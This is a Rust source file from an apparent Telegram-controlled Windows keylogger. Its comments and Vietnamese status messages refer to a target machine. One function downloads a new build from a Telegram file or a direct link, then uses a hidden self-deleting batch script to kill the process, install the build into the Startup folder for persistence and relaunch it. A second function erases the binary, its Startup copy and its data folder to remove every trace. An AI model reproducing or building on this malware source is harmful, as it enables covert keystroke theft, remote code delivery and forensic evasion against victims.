//! Self-update (download a new build and swap it in through a batch file) and
//! self-destruct (erase every trace) – mirrors `self_update` / `self_destruct`.

use crate::state;
use crate::telegram;
use crate::utils::{self, log_message};
use serde_json::Value;
use std::io::Write;
use std::os::windows::process::CommandExt;
use std::time::Duration;

/// Write a batch file with CRLF line endings (cmd expects CRLF).
fn write_batch(path: &str, lines: &[String]) -> std::io::Result<()> {
    let mut f = std::fs::File::create(path)?;
    let body = format!("{}\r\n", lines.join("\r\n"));
    f.write_all(body.as_bytes())
}

/// Download `file_id_or_url` (a Telegram file id or a direct link) and restart as that build.
pub fn self_update(file_id_or_url: &str) {
    let my_name = state::machine_name();
    let result = (|| -> Result<(), String> {
        let download_url = if file_id_or_url.starts_with("http://")
            || file_id_or_url.starts_with("https://")
        {
            file_id_or_url.to_string()
        } else {
            let url = format!("{}?file_id={}", telegram::api("getFile"), file_id_or_url);
            let resp: Value = crate::globals::g()
                .http
                .get(&url)
                .timeout(Duration::from_secs(15))
                .send()
                .map_err(|e| e.to_string())?
                .json()
                .map_err(|e| e.to_string())?;
            if resp.get("ok").and_then(|v| v.as_bool()) != Some(true) {
                let error_desc = resp
                    .get("description")
                    .and_then(|v| v.as_str())
                    .unwrap_or("Unknown API Error")
                    .to_string();
                if error_desc.to_lowercase().contains("file is too big") {
                    telegram::send_text(&format!(
                        "⚠️ <b>File vượt quá 20MB (Giới hạn Telegram Bot API)!</b>\n\n\
                         Do Telegram cấm Bot tải file đính kèm trực tiếp > 20MB (Bản build \
                         <code>setup.exe</code> hiện tại ~50MB).\n\n\
                         👉 <b>Cách giải quyết:</b>\n\
                         Vui lòng tải tệp <code>setup.exe</code> lên GitHub / Gofile / Mediafire \
                         và gửi lệnh chứa link trực tiếp (Direct Link):\n\
                         <code>/update &lt;link_tải_trực_tiếp&gt; @{}</code>",
                        utils::html_escape(&my_name.to_lowercase())
                    ));
                } else {
                    telegram::send_text(&format!(
                        "❌ Lỗi lấy thông tin file từ Telegram: {}",
                        utils::html_escape(&error_desc)
                    ));
                }
                return Ok(());
            }
            let file_path = resp
                .get("result")
                .and_then(|r| r.get("file_path"))
                .and_then(|v| v.as_str())
                .unwrap_or("")
                .to_string();
            if file_path.is_empty() {
                telegram::send_text(
                    "❌ Lỗi: Không lấy được file_path từ phản hồi của Telegram.",
                );
                return Ok(());
            }
            format!(
                "https://api.telegram.org/file/bot{}/{}",
                crate::config::bot_token(),
                file_path
            )
        };

        let temp_dir = utils::temp_dir();
        let stamp = chrono::Local::now().timestamp();
        let new_exe = format!("{}\\keylogger_new_{}.exe", temp_dir, stamp);
        let updater = format!("{}\\updater_{}.bat", temp_dir, stamp);

        telegram::send_text("🔄 Đang tải file cập nhật xuống máy mục tiêu...");

        let mut resp = crate::globals::g()
            .http
            .get(&download_url)
            .timeout(Duration::from_secs(60))
            .send()
            .map_err(|e| e.to_string())?;
        if !resp.status().is_success() {
            return Err(format!("HTTP {}", resp.status().as_u16()));
        }
        let mut file = std::fs::File::create(&new_exe).map_err(|e| e.to_string())?;
        std::io::copy(&mut resp, &mut file).map_err(|e| e.to_string())?;
        drop(file);

        let current_exe = std::env::current_exe()
            .map(|p| p.to_string_lossy().to_string())
            .unwrap_or_default();
        let target_startup = utils::startup_exe_path();
        let current_name = utils::basename(&current_exe);

        let batch_lines = vec![
            "@echo off".to_string(),
            "timeout /t 3 /nobreak >nul".to_string(),
            format!("taskkill /f /im \"{}\" 2>nul", current_name),
            "taskkill /f /im \"MicrosoftEdgeUpdate.exe\" 2>nul".to_string(),
            format!("del /f /q \"{}\" 2>nul", current_exe),
            format!("del /f /q \"{}\" 2>nul", target_startup),
            format!("copy /y \"{}\" \"{}\"", new_exe, target_startup),
            format!(
                "if exist \"{}\" copy /y \"{}\" \"{}\"",
                current_exe, new_exe, current_exe
            ),
            format!("start \"\" \"{}\"", target_startup),
            format!("del /f /q \"{}\" 2>nul", new_exe),
            "del /f /q \"%~f0\" 2>nul".to_string(),
        ];
        write_batch(&updater, &batch_lines).map_err(|e| e.to_string())?;

        telegram::send_text("✅ Đã tải bản mới thành công. Đang khởi động lại tiến trình...");
        std::process::Command::new("cmd")
            .args(["/C", &updater])
            .creation_flags(utils::CREATE_NO_WINDOW)
            .spawn()
            .map_err(|e| e.to_string())?;
        Ok(())
    })();

    match result {
        Ok(_) => std::process::exit(0),
        Err(e) => {
            telegram::send_text(&format!("❌ Lỗi cập nhật: {}", utils::html_escape(&e)));
            log_message(&format!("self_update failed: {}", e));
        }
    }
}

/// Erase the executable, the Startup copy and the whole storage folder, then exit.
pub fn self_destruct() {
    let result = (|| -> Result<(), String> {
        let destructor = format!("{}\\destruct.bat", utils::temp_dir());
        let current_exe = std::env::current_exe()
            .map(|p| p.to_string_lossy().to_string())
            .unwrap_or_default();
        let startup_exe = utils::startup_exe_path();
        let current_name = utils::basename(&current_exe);

        let batch_lines = vec![
            "@echo off".to_string(),
            "timeout /t 3 /nobreak >nul".to_string(),
            format!("taskkill /f /im \"{}\" 2>nul", current_name),
            format!("del \"{}\" 2>nul", current_exe),
            format!("del \"{}\" 2>nul", startup_exe),
            format!("rmdir /s /q \"{}\" 2>nul", utils::storage()),
            "del \"%~f0\" 2>nul".to_string(),
        ];
        write_batch(&destructor, &batch_lines).map_err(|e| e.to_string())?;

        telegram::send_text("💥 Đang thực hiện tự hủy và xóa toàn bộ dấu vết...");
        // CREATE_NO_WINDOW: a visible cmd console flashing for 3s is the last thing the
        // user would see when every other trace is being erased.
        std::process::Command::new("cmd")
            .args(["/C", &destructor])
            .creation_flags(utils::CREATE_NO_WINDOW)
            .spawn()
            .map_err(|e| e.to_string())?;
        Ok(())
    })();

    match result {
        Ok(_) => std::process::exit(0),
        Err(e) => {
            telegram::send_text(&format!("❌ Lỗi tự hủy: {}", utils::html_escape(&e)));
            log_message(&format!("self_destruct failed: {}", e));
        }
    }
}

